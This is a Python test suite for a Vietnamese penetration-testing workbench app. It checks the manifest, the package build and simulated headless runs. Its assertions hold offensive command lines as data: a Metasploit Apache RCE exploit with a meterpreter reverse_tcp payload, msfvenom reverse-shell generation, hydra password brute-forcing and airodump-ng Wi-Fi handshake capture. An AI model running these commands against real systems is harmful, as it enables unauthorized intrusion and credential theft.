import importlib.util
import json
import os
import shutil
import struct
import subprocess
import tempfile
import unittest
import zipfile
from pathlib import Path


PROJECT = Path(__file__).resolve().parents[1]
REPO = PROJECT.parents[1]
HOST_RUNNERS = (
    REPO / "build" / "qeapp-host" / "qeaf-run-host.exe",
    REPO / "sdk" / "simulator" / "win32" / "build" / "qeaf-run-host.exe",
)

# Touch scripts use canvas coordinates (720x1560); touches are injected right
# after start(), before the tick loop, exactly like `qeaf-run-host`.
TAB = lambda n: "%d,1500,1;%d,1500,0" % (60 + n * 120, 60 + n * 120)

MODULE_MARKERS = (
    # API / lifecycle logs
    b"stryker: create (ABI v8, Nmap/Metasploit/Nuclei/Hydra workbench)",
    b"stryker: start (4 tools, 6 modules, 5 wifi nets, 4 templates)",
    # real Debian ARM64 command lines carried by the app
    b"nmap ",
    b"nuclei -u http://",
    b"msfconsole -q -x",
    b"hydra -l admin",
    b"x11vnc -display :0 -forever -shared -rfbauth /root/.vnc/passwd -rfbport 5900",
    b"msfvenom -p linux/arm64/meterpreter/reverse_tcp LHOST=",
    b"enum4linux-ng -A",
    b"ffuf -u http://",
    b"testssl.sh --fast",
    b"airodump-ng",
    b"wash -i",
    b"exploit/multi/http/apache_normalize_path_rce",
    b"exploit/linux/samba/is_known_pipename",
    b"auxiliary/scanner/ssh/ssh_login",
    b"CVE-2021-41773",
    # Wi-Fi access points and Exploit Hub module names
    b"Violet-Office",
    b"HomeNet_5G",
    b"CafeFreeWiFi",
    b"LegacyAP",
    b"Corp-Guest",
    # Vietnamese UI strings (embedded Roboto 4-bit, not a pixel font)
    b"B\xe1\xbb\x99 c\xc3\xb4ng c\xe1\xbb\xa5 ki\xe1\xbb\x83m th\xe1\xbb\xad x\xc3\xa2m nh\xe1\xba\xadp",
    "MỤC TIÊU KIỂM THỬ".encode("utf-8"),
    "Chưa có đầu ra".encode("utf-8"),
    "Chạy kiểm tra".encode("utf-8"),
    "Rủi ro cao".encode("utf-8"),
    "Nghiêm trọng".encode("utf-8"),
    "Tùy biến".encode("utf-8"),
)


class StrykerProjectTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        spec = importlib.util.spec_from_file_location(
            "project_compiler", PROJECT / "compiler" / "qecompile.py")
        launcher = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(launcher)
        cls.compiler, sdk_path = launcher.load_compiler()
        cls.sdk = cls.compiler.load_sdk(sdk_path)
        cls.qen = cls.compiler.load_qen()

        cls.shared = tempfile.TemporaryDirectory(prefix="stryker-shared-")
        try:
            copy = Path(cls.shared.name).resolve() / "project"
            shutil.copytree(PROJECT, copy,
                            ignore=shutil.ignore_patterns("build", "__pycache__"))
            # The manifest targets the phone (arm64); the host executes x86_64.
            package = cls.compiler.compile_project(copy, "release", cls.sdk,
                                                   target="x86_64")
            cls.unpacked = Path(cls.shared.name) / "unpacked"
            with zipfile.ZipFile(package) as archive:
                archive.extractall(cls.unpacked)
            cls.package_ready = True
        except Exception as exc:  # pragma: no cover - surfaced in tests
            cls.package_error = exc
            cls.unpacked = None
            cls.package_ready = False

    @classmethod
    def tearDownClass(cls):
        cls.shared.cleanup()

    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="stryker-test-")
        self.addCleanup(self.temp.cleanup)
        self.project = Path(self.temp.name).resolve() / "project-copy"
        shutil.copytree(PROJECT, self.project,
                        ignore=shutil.ignore_patterns("build", "__pycache__"))

    # ---- static project checks -------------------------------------------

    def test_manifest_and_module(self):
        manifest = json.loads((self.project / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(self.sdk.validate_manifest(manifest), [])
        self.assertEqual(manifest["id"], "org.vqeaf.stryker")
        self.assertEqual(manifest["name"], "StrykerApp")
        self.assertEqual(manifest["version"], "1.0.0")
        self.assertEqual(manifest["runtime"], "native")
        self.assertEqual(manifest["abi_version"], 8)
        self.assertEqual(manifest["font"], "roboto")
        self.assertEqual(manifest["architecture"], ["arm64"])
        self.assertEqual(manifest["min_os"], "0.3.0")
        self.assertEqual(set(manifest["permissions"]),
                         {"ui.display", "input.receive", "storage.read"})
        for word in ("Nmap", "Metasploit", "Nuclei", "Hydra"):
            self.assertIn(word, manifest["description"])
        module = (self.project / manifest["entry"]).read_bytes()
        self.assertGreater(len(module), 100_000)  # code + 4-bit Roboto atlas
        self.assertEqual(self.qen.validate_module(module, manifest["architecture"][0]), [])
        imports, exports = self.qen.read_tables(module)
        self.assertIn("qeaf_app_api_v8", imports)
        self.assertNotIn("qeaf_app_api_v6", imports)
        self.assertNotIn("qeaf_app_api_v7", imports)
        names = {name for name, _ in exports}
        self.assertEqual(names, {"create", "start", "pause", "resume", "stop",
                                 "destroy", "on_input", "on_tick"})
        for marker in MODULE_MARKERS:
            self.assertIn(marker, module, marker)

    def test_sources_generate_commands_without_exec_api(self):
        source = (self.project / "src" / "main.c").read_text(encoding="utf-8")
        for include in ('#include "qeaf_api.h"', '#include "qeaf_material.h"',
                        '#include "qeaf_native_abi.h"',
                        '#include "qeaf_os_services.h"',
                        '#include "font_data.h"'):
            self.assertIn(include, source)
        # Command builders for every integrated Debian ARM64 tool.
        for builder in ("static void scan_command(", "static void wifi_command(",
                        "static void exploit_command(", "static void hydra_command(",
                        "static void vnc_command(", "static void ssh_command(",
                        "static void custom_command(", "static void expand_cmd("):
            self.assertIn(builder, source, builder)
        for literal in (
            '"nmap "', '"nuclei -u http://"', '"nmcli -f SSID,BSSID,CH,SIGNAL,SECURITY dev wifi list ifname wlan0"',
            '"airodump-ng wlan0mon --band abg -w /root/cap/wifi"', '"wash -i wlan0mon --ignore-fcs"',
            '"airodump-ng -c "', '"msfconsole -q -x \\"use "', '"hydra -l admin -P /usr/share/wordlists/rockyou.txt "',
            '"x11vnc -display :0 -forever -shared -rfbauth /root/.vnc/passwd -rfbport 5900"',
            '"ssh -p 22 root@"', '"curl -skI http://<target>"', '"enum4linux-ng -A <target>"',
            '"testssl.sh --fast <target>"', '" -oX - "', '"-severity critical,high -silent"',
        ):
            self.assertIn(literal, source, literal)
        # Real clipboard copy through ABI v8 and no process spawning (ABI v6-v9
        # has no exec call; the job runner is a labelled local simulation).
        self.assertIn("qeaf_clip_set_text(", source)
        self.assertIn("stryker: copy ", source)
        self.assertIn("MÔ PHỎNG CỤC BỘ", source)
        self.assertIn("qeaf_api_v8(", source)
        for forbidden in ("system(", "popen(", "execv", "fork(", "posix_spawn("):
            self.assertNotIn(forbidden, source, forbidden)
        # Text is drawn from the embedded 4-bit Roboto atlas via blit_pixels.
        self.assertIn("vq_font_alpha(", source)
        self.assertIn("->blit_pixels(", source)
        self.assertIn("->fill_rounded_rect(", source)
        # Job engine and headless markers.
        for marker in ("stryker: job start ", "stryker: job done ", "stryker: cmd ",
                       "stryker: busy", "stryker: job cancel ", "stryker: target set ",
                       "stryker: tab ", "stryker: vnc on", "stryker: ssh on",
                       "stryker: custom add n=", "stryker: custom disabled",
                       "stryker: scan nmap started", "stryker: scan nuclei started",
                       "stryker: exploit module=", "stryker: hydra service=",
                       "stryker: custom run="):
            self.assertIn(marker, source, marker)

    def test_font_icon_and_tools_assets(self):
        header = (self.project / "src" / "font_data.h").read_text(encoding="utf-8")
        for token in ("STRYKER_FONT_DATA_H", "VQ_FONT_FACE_BODY", "VQ_FONT_FACE_TITLE",
                      "vq_font_alpha", "4-bit"):
            self.assertIn(token, header)
        font_c = (self.project / "src" / "font_data.c").read_text(encoding="utf-8")
        self.assertIn("Roboto", font_c)
        self.assertIn("Google Fonts, OFL", font_c)
        self.assertGreater(len(font_c), 190_000)
        self.assertGreater(len((self.project / "src" / "libc.c").read_text(encoding="utf-8")), 200)
        generator = (self.project / "tools" / "make_font.py").read_text(encoding="utf-8")
        self.assertIn('"fonts" / "Roboto" / "static" / "Roboto-Regular.ttf"', generator)
        self.assertIn("Google Fonts", generator)
        self.assertIn("4-bit", generator)
        icon = (self.project / "assets" / "icon.rgba").read_bytes()
        self.assertEqual(len(icon), 64 * 64 * 4)
        png = (self.project / "assets" / "icon.png").read_bytes()
        self.assertEqual(png[:8], b"\x89PNG\r\n\x1a\n")
        self.assertEqual(struct.unpack(">II", png[16:24]), (256, 256))
        icon_tool = (self.project / "tools" / "make_icon.py").read_text(encoding="utf-8")
        self.assertIn("icon.rgba", icon_tool)
        self.assertIn("icon.png", icon_tool)

    def test_release_and_debug_packages(self):
        config = json.loads((self.project / "packaging" / "package.json").read_text(encoding="utf-8"))
        self.assertEqual(config["name"], "stryker")
        for mode, folder in (("release", "releases"), ("debug", "debug")):
            with self.subTest(mode=mode):
                package = self.compiler.compile_project(self.project, mode, self.sdk)
                self.assertEqual(package, self.project / "build" / folder / "stryker.qeapp")
                self.assertEqual(self.sdk.validate_package(package), [])
                with zipfile.ZipFile(package) as archive:
                    self.assertIsNone(archive.testzip())
                    names = archive.namelist()
                    self.assertFalse(any(name.startswith(("build/", "compiler/", "tests/",
                                                          "packaging/", "tools/"))
                                         or name in ("build.py", "README.md") for name in names))
                    self.assertTrue(all(item.compress_type == zipfile.ZIP_STORED
                                        for item in archive.infolist()))
                    manifest = json.loads(archive.read("manifest.json"))
                    self.assertTrue(manifest["entry"].endswith(".qen"))
                    module = archive.read(manifest["entry"])
                    self.assertEqual(self.qen.validate_module(module, manifest["architecture"][0]), [])
                    self.assertEqual(len(archive.read(manifest["icon"])), 64 * 64 * 4)
                    self.assertEqual(archive.read("assets/icon.png"),
                                     (self.project / "assets" / "icon.png").read_bytes())
                    self.assertIn(b"stryker: create", module)

    def test_missing_prebuilt_module_is_rebuilt_from_source(self):
        manifest = json.loads((self.project / "manifest.json").read_text(encoding="utf-8"))
        (self.project / manifest["entry"]).unlink()
        package = self.compiler.compile_project(self.project, "release", self.sdk)
        with zipfile.ZipFile(package) as archive:
            module = archive.read(manifest["entry"])
        self.assertEqual(self.qen.validate_module(module, manifest["architecture"][0]), [])
        self.assertIn(b"stryker: create (ABI v8, Nmap/Metasploit/Nuclei/Hydra workbench)", module)

    # ---- headless runs through qeaf-run-host -----------------------------

    def run_app(self, ticks, touches=None):
        runner = next((p for p in HOST_RUNNERS if p.is_file()), None)
        if runner is None:
            self.skipTest("qeaf-run-host.exe is not built on this machine")
        if not self.package_ready:
            self.fail("package build failed: %r" % getattr(self, "package_error", None))
        env = dict(os.environ, QEAF_HEADLESS="1", QEAF_TEST_TICKS=str(ticks),
                   QEAF_TICK_MS="100")
        if touches:
            env["QEAF_TEST_TOUCHES"] = touches
        proc = subprocess.run([str(runner), str(self.unpacked)], env=env,
                              capture_output=True, text=True, encoding="utf-8",
                              errors="replace", timeout=120)
        self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
        out = proc.stdout + proc.stderr
        self.assertNotIn("load failed", out)
        self.assertNotIn("ERROR event", out)
        return out

    def test_headless_start_and_dashboard_navigation(self):
        out = self.run_app(3)
        self.assertIn("[app] stryker: create (ABI v8, Nmap/Metasploit/Nuclei/Hydra workbench)", out)
        self.assertIn("[app] stryker: start (4 tools, 6 modules, 5 wifi nets, 4 templates)", out)
        self.assertIn("qeaf-run: abi=8", out)
        self.assertIn("qeaf-run: test ticks=3 dt=100", out)
        self.assertIn("[app] stryker: stop", out)

        tool = self.run_app(2, "100,820,1;100,820,0")  # dashboard Nmap tile
        self.assertIn("[app] stryker: tool Nmap", tool)
        self.assertIn("[app] stryker: tab 1", tool)

        tabs = self.run_app(2, ";".join(TAB(n) for n in (2, 3, 4, 5, 0)))
        for n in (2, 3, 4, 5):
            self.assertIn("[app] stryker: tab %d" % n, tabs)

    def test_headless_nmap_and_nuclei_scans(self):
        nmap = self.run_app(25, TAB(1) + ";128,422,1;128,422,0")  # Chạy quét
        self.assertIn("[app] stryker: job start nmap sc=0 target=192.168.1.10", nmap)
        self.assertIn("[app] stryker: cmd nmap -T4 -F -Pn -oX - 192.168.1.10", nmap)
        self.assertIn("[app] stryker: scan nmap started", nmap)
        self.assertIn("[app] stryker: job done nmap sc=0 findings=3", nmap)
        self.assertEqual(nmap.count("stryker: job done"), 1)

        mid = self.run_app(5, TAB(1) + ";128,422,1;128,422,0")
        self.assertIn("[app] stryker: job start nmap sc=0", mid)
        self.assertNotIn("job done nmap", mid)

        nuclei = self.run_app(22, TAB(1) + ";276,150,1;276,150,0;180,216,1;180,216,0;128,422,1;128,422,0")
        self.assertIn("[app] stryker: engine nuclei", nuclei)
        self.assertIn("[app] stryker: nuclei preset=1", nuclei)
        self.assertIn("[app] stryker: job start nuclei sc=1 target=192.168.1.10", nuclei)
        self.assertIn("[app] stryker: cmd nuclei -u http://192.168.1.10 -tags config,exposure -silent", nuclei)
        self.assertIn("[app] stryker: scan nuclei started", nuclei)
        self.assertIn("[app] stryker: job done nuclei sc=1 findings=3", nuclei)

        vuln = self.run_app(28, TAB(1) + ";590,216,1;590,216,0;128,422,1;128,422,0")
        self.assertIn("[app] stryker: nmap preset=4", vuln)
        self.assertIn("[app] stryker: job start nmap sc=4 target=192.168.1.10", vuln)
        self.assertIn("[app] stryker: cmd nmap -sV --script vuln -Pn -oX - 192.168.1.10", vuln)
        self.assertIn("[app] stryker: job done nmap sc=4 findings=2", vuln)

    def test_headless_wifi_audit_and_handshake(self):
        audit = self.run_app(22, TAB(2) + ";360,440,1;360,440,0;230,178,1;230,178,0;128,938,1;128,938,0")
        self.assertIn("[app] stryker: wifi select net=2", audit)
        self.assertIn("[app] stryker: wifi mode select=1", audit)
        self.assertIn("[app] stryker: cmd airodump-ng wlan0mon --band abg -w /root/cap/wifi", audit)
        self.assertIn("[app] stryker: wifi mode=1 net=2", audit)
        self.assertIn("[app] stryker: job done wifi sc=1 findings=1", audit)

        handshake = self.run_app(22, TAB(2) + ";470,178,1;470,178,0;128,938,1;128,938,0")
        self.assertIn("[app] stryker: wifi mode select=3", handshake)
        self.assertIn("[app] stryker: cmd airodump-ng -c 6 --bssid A4:2B:8C:11:4E:20 -w /root/cap/Violet-Office wlan0mon", handshake)
        self.assertIn("[app] stryker: job done wifi sc=3 findings=1", handshake)

        scan = self.run_app(20, TAB(2) + ";128,938,1;128,938,0")
        self.assertIn("[app] stryker: cmd nmcli -f SSID,BSSID,CH,SIGNAL,SECURITY dev wifi list ifname wlan0", scan)
        self.assertIn("[app] stryker: job done wifi sc=0 findings=1", scan)

        wps = self.run_app(20, TAB(2) + ";350,178,1;350,178,0;128,938,1;128,938,0")
        self.assertIn("[app] stryker: cmd wash -i wlan0mon --ignore-fcs", wps)
        self.assertIn("[app] stryker: job done wifi sc=2 findings=1", wps)

    def test_headless_exploit_hub_and_filters(self):
        run = self.run_app(24, TAB(3) + ";128,1154,1;128,1154,0")
        self.assertIn("[app] stryker: job start exploit sc=0 target=192.168.1.10", run)
        self.assertIn("[app] stryker: cmd msfconsole -q -x \"use exploit/multi/http/apache_normalize_path_rce; "
                      "set RHOSTS 192.168.1.10; set RPORT 80; set LHOST 192.168.1.50; set LPORT 4444; "
                      "set PAYLOAD linux/x64/meterpreter/reverse_tcp; run; exit\"", run)
        self.assertIn("[app] stryker: exploit module=exploit/multi/http/apache_normalize_path_rce", run)
        self.assertIn("[app] stryker: job done exploit sc=0 findings=1", run)

        # The Auxiliary filter only exposes SSH (i=3) and SMB (i=4); the filter
        # auto-selects the first visible module, so move to row 1 then back.
        aux = self.run_app(16, TAB(3) + ";330,150,1;330,150,0;360,342,1;360,342,0;"
                                      "360,240,1;360,240,0;128,1154,1;128,1154,0")
        self.assertIn("[app] stryker: msf filter=2", aux)
        self.assertIn("[app] stryker: msf select i=4", aux)
        self.assertIn("[app] stryker: msf select i=3", aux)
        self.assertIn("[app] stryker: cmd msfconsole -q -x \"use auxiliary/scanner/ssh/ssh_login; "
                      "set RHOSTS 192.168.1.10; set RPORT 22; run; exit\"", aux)
        self.assertIn("[app] stryker: exploit module=auxiliary/scanner/ssh/ssh_login", aux)
        self.assertIn("[app] stryker: job done exploit sc=3 findings=1", aux)

        exploit_only = self.run_app(2, TAB(3) + ";180,150,1;180,150,0;360,330,1;360,330,0")
        self.assertIn("[app] stryker: msf filter=1", exploit_only)
        self.assertIn("[app] stryker: msf select i=1", exploit_only)

    def test_headless_remote_vnc_ssh_and_hydra(self):
        out = self.run_app(22, TAB(4) + ";640,148,1;640,148,0;640,406,1;640,406,0;"
                                      "360,318,1;360,318,0;360,576,1;360,576,0;"
                                      "128,822,1;128,822,0")
        self.assertIn("[app] stryker: vnc on", out)
        self.assertIn("[app] stryker: ssh on", out)
        self.assertIn("[app] stryker: copy VNC rc=0 len=76", out)
        self.assertIn("[app] stryker: copy SSH rc=0 len=47", out)
        self.assertIn("[app] stryker: job start hydra sc=0 target=192.168.1.10", out)
        self.assertIn("[app] stryker: cmd hydra -l admin -P /usr/share/wordlists/rockyou.txt SSH://192.168.1.10 -t 4", out)
        self.assertIn("[app] stryker: hydra service=SSH", out)
        self.assertIn("[app] stryker: job done hydra sc=0 findings=1", out)

        off = self.run_app(2, TAB(4) + ";640,148,1;640,148,0;640,406,1;640,406,0;"
                                       "640,148,1;640,148,0;640,406,1;640,406,0")
        self.assertIn("[app] stryker: vnc off", off)
        self.assertIn("[app] stryker: ssh off", off)

        ftp = self.run_app(20, TAB(4) + ";180,705,1;180,705,0;128,822,1;128,822,0")
        self.assertIn("[app] stryker: hydra service select=FTP", ftp)
        self.assertIn("[app] stryker: cmd hydra -l admin -P /usr/share/wordlists/rockyou.txt FTP://192.168.1.10 -t 4", ftp)
        self.assertIn("[app] stryker: job done hydra sc=1 findings=1", ftp)

    def test_headless_custom_templates(self):
        added = self.run_app(24, TAB(5) + ";616,136,1;616,136,0;128,994,1;128,994,0")
        self.assertIn("[app] stryker: custom add n=5", added)
        self.assertIn("[app] stryker: job start custom sc=4 target=192.168.1.10", added)
        self.assertIn("[app] stryker: cmd testssl.sh --fast 192.168.1.10", added)
        self.assertIn("[app] stryker: custom run=TLS Audit", added)
        self.assertIn("[app] stryker: job done custom sc=4 findings=1", added)

        full = self.run_app(2, TAB(5) + ";616,136,1;616,136,0;616,136,1;616,136,0;616,136,1;616,136,0")
        self.assertIn("[app] stryker: custom add n=5", full)
        self.assertIn("[app] stryker: custom add n=6", full)
        self.assertIn("[app] stryker: custom add full", full)

        disabled = self.run_app(2, TAB(5) + ";638,219,1;638,219,0;128,994,1;128,994,0")
        self.assertIn("[app] stryker: custom toggle i=0 on=0", disabled)
        self.assertIn("[app] stryker: custom disabled", disabled)
        self.assertNotIn("job start", disabled)

        first = self.run_app(22, TAB(5) + ";128,994,1;128,994,0")
        self.assertIn("[app] stryker: cmd curl -skI http://192.168.1.10", first)
        self.assertIn("[app] stryker: custom run=HTTP Headers", first)
        self.assertIn("[app] stryker: job done custom sc=0 findings=1", first)

    def test_headless_copy_busy_and_cancel(self):
        copied = self.run_app(2, TAB(1) + ";360,422,1;360,422,0")
        self.assertIn("[app] stryker: copy quét rc=0 len=34", copied)

        busy = self.run_app(2, TAB(1) + ";128,422,1;128,422,0;" + TAB(3) + ";128,1154,1;128,1154,0")
        self.assertIn("[app] stryker: job start nmap sc=0 target=192.168.1.10", busy)
        self.assertIn("[app] stryker: busy", busy)
        self.assertNotIn("job start exploit", busy)

        cancel = self.run_app(6, TAB(1) + ";128,422,1;128,422,0;600,422,1;600,422,0")
        self.assertIn("[app] stryker: job cancel nmap", cancel)
        self.assertNotIn("job done nmap", cancel)

    def test_headless_target_keyboard(self):
        # Open from the app bar target chip, clear, type 1 . 0, confirm.
        typed = self.run_app(3, "620,60,1;620,60,0;390,1368,1;390,1368,0;"
                                "54,1032,1;54,1032,0;54,1116,1;54,1116,0;666,1032,1;666,1032,0;"
                                "598,1368,1;598,1368,0;"
                                + TAB(1) + ";128,422,1;128,422,0")
        self.assertIn("[app] stryker: target edit", typed)
        self.assertIn("[app] stryker: target set 1.0", typed)
        self.assertIn("[app] stryker: cmd nmap -T4 -F -Pn -oX - 1.0", typed)

        cancel = self.run_app(2, "620,60,1;620,60,0;54,1032,1;54,1032,0;100,300,1;100,300,0")
        self.assertIn("[app] stryker: target edit", cancel)
        self.assertIn("[app] stryker: target cancel", cancel)
        self.assertNotIn("target set", cancel)

        empty = self.run_app(2, "620,60,1;620,60,0;390,1368,1;390,1368,0;598,1368,1;598,1368,0")
        self.assertIn("[app] stryker: target empty", empty)
        self.assertNotIn("target set", empty)


if __name__ == "__main__":
    unittest.main()
